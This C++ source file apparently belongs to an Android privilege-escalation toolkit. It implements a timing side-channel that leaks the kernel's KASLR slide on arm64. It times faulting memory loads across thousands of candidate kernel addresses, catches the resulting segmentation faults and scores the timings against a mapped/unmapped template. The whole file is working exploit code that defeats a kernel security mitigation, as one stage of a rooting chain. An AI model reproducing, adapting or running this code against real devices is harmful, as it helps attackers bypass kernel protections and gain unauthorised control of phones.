#include "route/sigreturn/kaslr_timing.h"

#if defined(__ANDROID__)
#include "common.h"

#include <sched.h>
#include <signal.h>
#include <setjmp.h>
#include <time.h>
#include <unistd.h>

#include <array>
#include <cerrno>
#include <cstdint>
#include <optional>
#include <vector>

using namespace lsprivilege::route::sigreturn;

namespace {
    constexpr uint32_t kCandidateSlots = 1u << 16;
    constexpr uint32_t kMaxTemplateSlots = 64;
    constexpr int32_t kMinPasses = 5;
    constexpr int64_t kWarmupMs = 1000;
    constexpr uint32_t kTimingCap = 60000;
    constexpr uint32_t kHighDelta = 2;
    constexpr uint32_t kLowDelta = 1;
    constexpr size_t kHistogramBins = 2048;

    sigjmp_buf g_fault_jump;
    volatile uint64_t g_fault_start = 0;
    volatile uint64_t g_fault_hit = 0;

    inline uint64_t read_ticks() noexcept {
#if defined(__aarch64__)
        uint64_t value = 0;
        __asm__ volatile("mrs %0, cntvct_el0" : "=r"(value));
        return value;
#else
        return 0;
#endif
    }

    void fault_signal_handler(int signo, siginfo_t *info, void *context) {
        (void) signo;
        (void) info;
        (void) context;
        g_fault_hit = read_ticks();
        siglongjmp(g_fault_jump, 1);
    }

    __attribute__((noinline)) uint64_t fault_load(uintptr_t addr) {
        uint64_t value = 0;
#if defined(__aarch64__)
        __asm__ volatile("ldr %0, [%1]" : "=r"(value) : "r"(addr) : "memory");
#else
        (void) addr;
#endif
        return value;
    }

    inline uint64_t timed_fault(uintptr_t addr) {
        if (sigsetjmp(g_fault_jump, 1) == 0) {
            g_fault_start = read_ticks();
            const uint64_t value = fault_load(addr);
            (void) value;
            g_fault_hit = read_ticks();
        }
        return g_fault_hit >= g_fault_start ? g_fault_hit - g_fault_start : 0;
    }

    int64_t monotonic_ms() noexcept {
        struct timespec now {};
        clock_gettime(CLOCK_MONOTONIC, &now);
        return static_cast<int64_t>(now.tv_sec) * 1000 +
               static_cast<int64_t>(now.tv_nsec / 1000000);
    }

    void warm_cpu(int64_t duration_ms) noexcept {
        const int64_t end = monotonic_ms() + duration_ms;
        volatile uint64_t state = 1;
        do {
            for (int32_t i = 0; i < 10000; i++) {
                state = state * 6364136223846793005ULL + 1;
            }
        } while (monotonic_ms() < end);
        (void) state;
    }

    int32_t pin_highest_allowed_cpu(cpu_set_t *saved) noexcept {
        if (saved == nullptr ||
            sched_getaffinity(0, sizeof(*saved), saved) != 0) {
            return -1;
        }
        int32_t highest = -1;
        for (int32_t cpu = 0; cpu < CPU_SETSIZE; cpu++) {
            if (CPU_ISSET(cpu, saved)) highest = cpu;
        }
        if (highest < 0) return -1;
        cpu_set_t one;
        CPU_ZERO(&one);
        CPU_SET(highest, &one);
        if (sched_setaffinity(0, sizeof(one), &one) != 0) return -1;
        return highest;
    }

    struct SignalScope final {
        struct sigaction old_segv {};
        struct sigaction old_bus {};
        bool installed_segv = false;
        bool installed_bus = false;

        bool install() noexcept {
            struct sigaction action {};
            action.sa_sigaction = fault_signal_handler;
            action.sa_flags = SA_SIGINFO;
            sigemptyset(&action.sa_mask);
            if (sigaction(SIGSEGV, &action, &old_segv) != 0) return false;
            installed_segv = true;
            if (sigaction(SIGBUS, &action, &old_bus) != 0) return false;
            installed_bus = true;
            return true;
        }

        void restore() noexcept {
            if (installed_bus) (void) sigaction(SIGBUS, &old_bus, nullptr);
            if (installed_segv) (void) sigaction(SIGSEGV, &old_segv, nullptr);
            installed_bus = false;
            installed_segv = false;
        }

        ~SignalScope() noexcept { restore(); }
    };
} // namespace

namespace lsprivilege::route::sigreturn {
    std::optional<std::uintptr_t> leak_kaslr_slide_timing(
        const TimingSlideConfig &config) noexcept {
        if (config.image_text_base == 0 || config.kaslr_align < 2 ||
            (config.kaslr_align & (config.kaslr_align - 1)) != 0 ||
            config.mapped_prefix_slots == 0 ||
            config.unmapped_hole_slots == 0 ||
            config.mapped_suffix_slots == 0) {
            return std::nullopt;
        }
        const uint64_t template_slots =
                static_cast<uint64_t>(config.mapped_prefix_slots) +
                static_cast<uint64_t>(config.unmapped_hole_slots) +
                static_cast<uint64_t>(config.mapped_suffix_slots);
        if (template_slots > kMaxTemplateSlots) return std::nullopt;

        const int32_t saved_errno = errno;
        cpu_set_t saved_affinity;
        const int32_t cpu = pin_highest_allowed_cpu(&saved_affinity);
        const bool have_saved_affinity =
                cpu >= 0 || sched_getaffinity(0, sizeof(saved_affinity),
                                              &saved_affinity) == 0;
        SignalScope signals;
        if (!signals.install()) {
            if (have_saved_affinity) {
                (void) sched_setaffinity(0, sizeof(saved_affinity),
                                         &saved_affinity);
            }
            errno = saved_errno;
            return std::nullopt;
        }

        const int64_t started_ms = monotonic_ms();
        warm_cpu(kWarmupMs);

        const size_t scan_slots =
                static_cast<size_t>(kCandidateSlots) + template_slots + 1;
        std::vector<uint32_t> values(scan_slots, UINT32_MAX);
        for (int32_t pass = 0; pass < kMinPasses; pass++) {
            for (size_t index = 0; index < scan_slots; index++) {
                const uintptr_t addr = index == 0
                        ? config.image_text_base - config.kaslr_align
                        : config.image_text_base +
                                  static_cast<uintptr_t>(index - 1) *
                                          config.kaslr_align;
                const uint64_t delta = timed_fault(addr);
                const uint32_t capped =
                        static_cast<uint32_t>(delta > kTimingCap
                                                      ? kTimingCap : delta);
                if (capped < values[index]) values[index] = capped;
            }
        }

        const int64_t elapsed_ms = monotonic_ms() - started_ms;
        if (have_saved_affinity) {
            (void) sched_setaffinity(0, sizeof(saved_affinity),
                                     &saved_affinity);
        }
        signals.restore();

        std::array<uint32_t, kHistogramBins> histogram{};
        uint32_t baseline = 0;
        uint32_t baseline_count = 0;
        for (size_t index = 0; index < scan_slots; index++) {
            const uint32_t value = values[index];
            if (value >= kHistogramBins) continue;
            const uint32_t count = ++histogram[value];
            if (count > baseline_count) {
                baseline_count = count;
                baseline = value;
            }
        }
        errno = saved_errno;
        if (baseline_count < kCandidateSlots / 16) {
            pr_warning("[kaslr-timing] flat timing histogram count=%u cpu=%d\n",
                       baseline_count, cpu);
            return std::nullopt;
        }
        uint32_t baseline_upper = baseline;
        const uint32_t significance = baseline_count / 100 > 16
                ? baseline_count / 100 : 16;
        if (baseline + 1 < kHistogramBins &&
            histogram[baseline + 1] >= significance) {
            baseline_upper = baseline + 1;
        }
        const uint32_t high_threshold = baseline_upper + kHighDelta;
        const uint32_t low_threshold = baseline_upper + kLowDelta;
        const uint32_t high_total = config.mapped_prefix_slots +
                                    config.mapped_suffix_slots;
        const uint32_t low_total = config.unmapped_hole_slots + 2;

        int32_t best_slot = -1;
        uint32_t best_high = 0;
        uint32_t best_low = 0;
        bool tie = false;
        for (uint32_t slot = 0; slot < kCandidateSlots; slot++) {
            const size_t base = static_cast<size_t>(slot) + 1;
            uint32_t high_hits = 0;
            for (uint32_t rel = 0; rel < config.mapped_prefix_slots; rel++) {
                if (values[base + rel] >= high_threshold) high_hits++;
            }
            for (uint32_t rel = 0; rel < config.mapped_suffix_slots; rel++) {
                const size_t at = base + config.mapped_prefix_slots +
                                  config.unmapped_hole_slots + rel;
                if (values[at] >= high_threshold) high_hits++;
            }
            uint32_t low_hits = 0;
            if (values[base - 1] <= low_threshold) low_hits++;
            for (uint32_t rel = 0; rel < config.unmapped_hole_slots; rel++) {
                if (values[base + config.mapped_prefix_slots + rel] <=
                    low_threshold) {
                    low_hits++;
                }
            }
            if (values[base + template_slots] <= low_threshold) low_hits++;

            if (high_hits > best_high ||
                (high_hits == best_high && low_hits > best_low)) {
                best_high = high_hits;
                best_low = low_hits;
                best_slot = static_cast<int32_t>(slot);
                tie = false;
            } else if (high_hits == best_high && low_hits == best_low) {
                tie = true;
            }
        }

        pr_info("[kaslr-timing] cpu=%d baseline=%u high=%u low=%u "
                "high_score=%u/%u low_score=%u/%u slot=%d elapsed=%lldms\n",
                cpu, baseline, high_threshold, low_threshold,
                best_high, high_total, best_low, low_total,
                best_slot, static_cast<long long>(elapsed_ms));
        if (best_slot < 0 || tie || best_high != high_total ||
            best_low + 2 < low_total) {
            return std::nullopt;
        }
        return static_cast<std::uintptr_t>(best_slot) * config.kaslr_align;
    }
} // namespace lsprivilege::route::sigreturn

#else

namespace lsprivilege::route::sigreturn {
    std::optional<std::uintptr_t> leak_kaslr_slide_timing(
        const TimingSlideConfig &config) noexcept {
        (void) config;
        return std::nullopt;
    }
} // namespace lsprivilege::route::sigreturn

#endif
